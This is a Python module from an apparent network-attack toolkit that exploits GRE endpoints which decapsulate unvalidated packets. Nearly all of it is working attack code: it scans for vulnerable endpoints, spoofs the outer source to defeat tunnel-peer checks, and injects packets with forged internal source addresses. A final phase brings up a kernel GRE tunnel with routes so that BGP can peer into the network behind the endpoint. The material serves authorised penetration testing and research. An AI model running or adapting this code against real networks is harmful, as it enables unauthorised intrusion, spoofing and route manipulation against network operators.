"""GRE tunnel-injection reconnaissance.

GRE (RFC 2784) encapsulates an arbitrary inner packet in a thin GRE header
inside an outer IP packet (IP protocol 47). A tunnel endpoint that receives a
GRE packet decapsulates the inner packet and routes it onward. The weakness --
CVE-2024-7595 / CERT/CC VU#199397 (Vanhoef & Beitis) -- is that many endpoints
decapsulate **any** GRE packet addressed to them without checking that the outer
source IP is their configured tunnel peer. So a host with mere IP reachability to
such an endpoint can wrap an inner packet of its choosing in GRE, send it to the
endpoint, and have it injected into the network **behind** the endpoint.

GRE's optional key (RFC 2890) is a 32-bit cleartext selector, not authentication:
where an endpoint requires a key it is spoofable, and common/default keys are
worth trying. This module does not brute-force the full 32-bit space.

This is the GRE companion to the VXLAN work (Tung Hoang, "From Spoofing to
Tunneling", BH USA 2025 / DEF CON 33). ``scan()`` proves an endpoint
decapsulates unvalidated by sending a GRE-wrapped ICMP echo whose inner source
is our own (reachable) address and watching for the echo reply to come back
**un-encapsulated** -- the signature of decapsulate-and-route. Keep it to a
single authorised target.
"""

from scapy.all import (
    IP, GRE, ICMP, AsyncSniffer, conf, get_if_addr, L3RawSocket,
)

import ipaddress
import random
import subprocess
import time as _time

import sys
sys.path.append("..")

# IP protocol number for GRE.
GRE_PROTO = 47


def encapsulate(target_ip, inner_pkt, key=None, seqnum=None, ttl=64, outer_src=None):
    """Wrap an inner IP packet in GRE addressed to ``target_ip``.

    ``inner_pkt`` is a scapy packet starting at the IP layer (the inner payload).
    If ``key`` is given the GRE key-present bit is set and the 32-bit key carried
    (RFC 2890); ``seqnum`` likewise sets the sequence-number field. Returns the
    full outer-IP/GRE/inner packet, ready to ``send()`` at L3.

    ``outer_src`` spoofs the outer IPv4 source. Endpoints that validate the
    tunnel source (e.g. RouterOS, which decapsulates only from the configured
    peer) ignore GRE from anyone else; setting ``outer_src`` to the configured
    peer's address defeats that while the inner source still routes the reply
    back to us. Left unset, the kernel uses the interface address as before.
    """
    gre = GRE()
    if key is not None:
        gre.key_present = 1
        gre.key = int(key)
    if seqnum is not None:
        gre.seqnum_present = 1
        gre.sequence_number = int(seqnum)
    outer = IP(dst=target_ip, ttl=ttl, proto=GRE_PROTO)
    if outer_src is not None:
        outer.src = outer_src
    return outer / gre / inner_pkt


def build_icmp_probe(target_ip, inner_src, inner_dst, key=None, ident=None, seq=0,
                     outer_src=None):
    """Craft a GRE-encapsulated ICMP echo request for scanning ``target_ip``.

    The inner packet is ``IP(src=inner_src, dst=inner_dst)/ICMP(echo)``. Set
    ``inner_src`` to an address that routes back to you: if the endpoint
    decapsulates and routes the inner packet, ``inner_dst`` answers and the echo
    reply returns to ``inner_src`` as an ordinary (un-encapsulated) IP packet --
    the proof that the endpoint decapsulated unvalidated GRE.
    """
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    inner = IP(src=inner_src, dst=inner_dst) / ICMP(type=8, id=ident, seq=seq)
    pkt = encapsulate(target_ip, inner, key=key, outer_src=outer_src)
    return pkt, ident


def parse_echo_reply(packet, inner_src, inner_dst=None, ident=None):
    """Return reply intel if ``packet`` is an ICMP echo reply to our probe, else None.

    A decapsulated-and-routed probe comes back as a plain ICMP echo reply
    addressed to ``inner_src`` (our probe's inner source). We match on that, and
    optionally on the responder ``inner_dst`` and the ICMP ``ident`` so a probe's
    reply can't be confused with unrelated ICMP. Returns a dict with the
    responder IP and the ICMP id/seq.
    """
    if not packet.haslayer(IP) or not packet.haslayer(ICMP):
        return None
    ip = packet[IP]
    icmp = packet[ICMP]
    # ICMP type 0 == echo reply.
    if icmp.type != 0:
        return None
    if ip.dst != inner_src:
        return None
    if inner_dst is not None and ip.src != inner_dst:
        return None
    if ident is not None and getattr(icmp, 'id', None) != ident:
        return None
    return {'responder': ip.src, 'id': getattr(icmp, 'id', None),
            'seq': getattr(icmp, 'seq', None)}


def inner_probe_targets(overlay_cidr):
    """Pick inner ICMP target(s) for a suspected network behind the endpoint.

    Given the subnet you expect behind the endpoint, probe the two addresses most
    likely to answer: the first usable host (``.1``, the typical gateway/SVI) and
    the last usable host. Returns a list of target IP strings.
    """
    net = ipaddress.ip_network(str(overlay_cidr), strict=False)
    hosts = list(net.hosts())
    if not hosts:
        return [str(net.network_address)]
    targets = [str(hosts[0])]
    if len(hosts) > 1:
        targets.append(str(hosts[-1]))
    return targets


def _default_inner_src(iface, inner_src=None):
    """Our reachable source address for probe replies (iface IP unless overridden)."""
    if inner_src:
        return inner_src
    try:
        return get_if_addr(iface)
    except Exception:
        return conf.route.route('0.0.0.0')[1]


def _send(pkt, iface, count=1):
    """Send an outer-IP packet, letting the kernel route and resolve the next hop.

    scapy's default L3 socket resolves the destination MAC itself and silently
    falls back to a broadcast frame when it can't (e.g. ARP not yet cached),
    which many endpoints ignore. A kernel raw socket (L3RawSocket) hands the
    packet to the OS so routing and ARP/neighbour resolution happen normally --
    correct for both on-link and routed GRE endpoints.
    """
    sock = L3RawSocket(iface=iface)
    try:
        for _ in range(count):
            sock.send(pkt)
    finally:
        sock.close()


def scan(target_ip, inner_targets, iface, inner_src=None, keys=None,
         timeout=2.0, progress=None, outer_src=None):
    """Test whether ``target_ip`` decapsulates unvalidated GRE and routes inward.

    For each inner target (and each candidate key, ``None`` meaning no key) send
    a GRE-wrapped ICMP echo and listen for the reply to return to ``inner_src``
    un-encapsulated. Returns a list of hit dicts:
    ``{inner_target, responder, key, id}``. An empty list means no decapsulation
    was observed (endpoint not vulnerable, filtered, or needs a key we didn't
    try).

    ``progress`` is an optional callable(inner_target, key, hit_or_None).
    """
    src = _default_inner_src(iface, inner_src)
    if keys is None:
        keys = [None]
    # Listen for echo replies addressed back to our inner source.
    bpf = 'icmp and dst host {}'.format(src)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(0.3)

    sent = []  # (inner_target, key, ident)
    for inner_dst in inner_targets:
        for key in keys:
            pkt, ident = build_icmp_probe(target_ip, src, inner_dst, key=key,
                                          outer_src=outer_src)
            _send(pkt, iface, count=2)
            sent.append((inner_dst, key, ident))

    _time.sleep(timeout)
    captured = sniffer.stop() or []

    hits = []
    seen = set()
    for inner_dst, key, ident in sent:
        hit = None
        for pkt in captured:
            info = parse_echo_reply(pkt, src, inner_dst=inner_dst, ident=ident)
            if info:
                dedup = (info['responder'], ident)
                if dedup in seen:
                    continue
                seen.add(dedup)
                hit = {'inner_target': inner_dst, 'responder': info['responder'],
                       'key': key, 'id': ident}
                hits.append(hit)
                break
        if progress:
            progress(inner_dst, key, hit)
    return hits


# ---------------------------------------------------------------------------
# Phase 2 -- injection
#
# Once scan() confirms an endpoint decapsulates unvalidated GRE, the same flaw
# lets us act *on* the network behind it, not just prove reachability. inject()
# encapsulates an inner packet of our choosing and sends it to the endpoint,
# which decapsulates and routes it inward. The inner source is ours to set: left
# as our own address it round-trips (a live foothold, captured when --gre-listen
# is on); set to a *trusted internal* address it spoofs that host onto the
# segment one-way -- traffic appearing to originate inside the far network.
#
# This is the access primitive the routing follow-through (Phase 3,
# --gre-connect) builds on: a kernel GRE netdev plus routopsy's OSPF/BGP engine.
# ---------------------------------------------------------------------------


def build_icmp_inner(inner_src, inner_dst, ident=None, seq=0, payload=b''):
    """Inner ICMP echo request for injection (IP(src,dst)/ICMP[/payload])."""
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    pkt = IP(src=inner_src, dst=inner_dst) / ICMP(type=8, id=ident, seq=seq)
    if payload:
        pkt = pkt / payload
    return pkt, ident


def inject(target_ip, inner_src, inner_dst, iface, key=None, count=3,
           interval=0.3, listen=0.0, progress=None, outer_src=None):
    """Inject a GRE-encapsulated ICMP echo into the network behind ``target_ip``.

    Sends ``count`` encapsulated echo requests ``IP(inner_src -> inner_dst)`` to
    the endpoint, ``interval`` seconds apart. ``inner_src`` can be spoofed to a
    trusted internal host (one-way injection) or left as our reachable address.
    If ``listen`` > 0 a sniffer runs for replies to ``inner_src`` and the
    captured responders are returned.

    Returns ``{'sent': n, 'ident': id, 'replies': [{'responder', 'seq'}, ...]}``.
    ``progress`` is an optional callable(seq_index, total).
    """
    _, ident = build_icmp_inner(inner_src, inner_dst)  # one ident for the run

    sniffer = None
    if listen and listen > 0:
        bpf = 'icmp and dst host {} and src host {}'.format(inner_src, inner_dst)
        sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
        sniffer.start()
        _time.sleep(0.3)

    sent = 0
    for seq in range(count):
        inner, _ = build_icmp_inner(inner_src, inner_dst, ident=ident, seq=seq)
        pkt = encapsulate(target_ip, inner, key=key, outer_src=outer_src)
        _send(pkt, iface, count=1)
        sent += 1
        if progress:
            progress(seq + 1, count)
        if seq + 1 < count:
            _time.sleep(interval)

    replies = []
    if sniffer is not None:
        _time.sleep(max(0.0, float(listen)))
        captured = sniffer.stop() or []
        seen = set()
        for pkt in captured:
            info = parse_echo_reply(pkt, inner_src, inner_dst=inner_dst, ident=ident)
            if info and info['seq'] not in seen:
                seen.add(info['seq'])
                replies.append({'responder': info['responder'], 'seq': info['seq']})

    return {'sent': sent, 'ident': ident, 'replies': replies}


# ---------------------------------------------------------------------------
# Phase 3 -- routing follow-through (kernel GRE netdev)
#
# inject() is scapy sending one-shot packets. To let routopsy's existing routing
# engine (FRR, which routopsy runs in a sibling container) peer *over* the
# vulnerable endpoint, give the OS a real kernel GRE tunnel to it and route the
# internal target(s) through that interface. Then BGP/OSPF speak over it with no
# engine changes -- the same trick as --vxlan-connect.
#
# Asymmetry to know: the endpoint decapsulates our GRE and routes the inner
# packet inward, but it has no GRE tunnel back to us, so a reachable internal
# speaker's replies return to our underlay address UN-encapsulated (arriving off
# the tunnel netdev). TCP-based BGP tolerates this -- a session matches on the
# 4-tuple regardless of which interface the reply lands on -- so BGP is the
# reliable follow-through here. OSPF's interface-bound multicast is not expected
# to adjacency across this asymmetric path.
# ---------------------------------------------------------------------------

GRE_IFNAME_DEFAULT = 'ropgre0'


def gre_interface_name(name=None):
    """Netdev name for the kernel GRE tunnel (default 'ropgre0', <=15 chars)."""
    return name or GRE_IFNAME_DEFAULT


def build_gre_tunnel_commands(endpoint, local_underlay, inner_cidr=None,
                              key=None, routes=None, name=None, ttl=64):
    """Build the ``ip`` argv lists that bring up a kernel GRE tunnel to ``endpoint``.

    Returns a list of command argv lists (no shell), in order:
      1. ip tunnel add <name> mode gre local <local_underlay> remote <endpoint>
         ttl <ttl> [key <key>]
      2. ip link set <name> up
      3. ip addr add <inner_cidr> dev <name>        (only if inner_cidr given)
      4. ip route add <route> dev <name>            (one per entry in routes)

    ``local_underlay`` is our underlay IP (the GRE outer source); ``endpoint`` is
    the vulnerable tunnel endpoint (outer destination). ``routes`` are internal
    destinations (e.g. a BGP peer /32) to steer through the tunnel so routopsy's
    engine reaches them via the decap. Pure/string-only for unit testing.
    """
    name = gre_interface_name(name)
    add = ['ip', 'tunnel', 'add', name, 'mode', 'gre',
           'local', str(local_underlay), 'remote', str(endpoint), 'ttl', str(int(ttl))]
    if key is not None:
        add += ['key', str(int(key))]
    cmds = [add, ['ip', 'link', 'set', name, 'up']]
    if inner_cidr:
        cmds.append(['ip', 'addr', 'add', str(inner_cidr), 'dev', name])
    for route in (routes or []):
        # Pin the preferred source to our underlay IP: the endpoint has no tunnel
        # back to us, so a reachable internal peer's replies must return to an
        # address it can route to -- our underlay IP, not whatever the kernel
        # would otherwise pick (e.g. a management interface).
        argv = ['ip', 'route', 'add', str(route), 'dev', name]
        if local_underlay:
            argv += ['src', str(local_underlay)]
        cmds.append(argv)
    return cmds


def build_gre_teardown_command(name=None):
    """Build the ``ip tunnel del`` argv list that removes the kernel GRE netdev."""
    return ['ip', 'tunnel', 'del', gre_interface_name(name)]


def bring_up_gre(endpoint, dev, inner_cidr=None, key=None, routes=None,
                 name=None, local_underlay=None, runner=None):
    """Create + bring up a kernel GRE tunnel to ``endpoint``. Returns its name.

    ``local_underlay`` defaults to ``dev``'s IPv4 address. Shells out to iproute2
    (must run as root). ``runner`` is an injectable callable(argv) -> None for
    tests; defaults to ``subprocess.check_call``. Cleans up a half-created
    interface on failure.
    """
    name = gre_interface_name(name)
    if local_underlay is None:
        local_underlay = get_if_addr(dev)
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    cmds = build_gre_tunnel_commands(endpoint, local_underlay, inner_cidr=inner_cidr,
                                     key=key, routes=routes, name=name)
    try:
        for argv in cmds:
            runner(argv)
    except Exception:
        try:
            runner(build_gre_teardown_command(name))
        except Exception:
            pass
        raise
    return name


def tear_down_gre(name=None, runner=None):
    """Delete the kernel GRE netdev by name. Returns True on success, else False."""
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    try:
        runner(build_gre_teardown_command(name))
        return True
    except Exception:
        return False
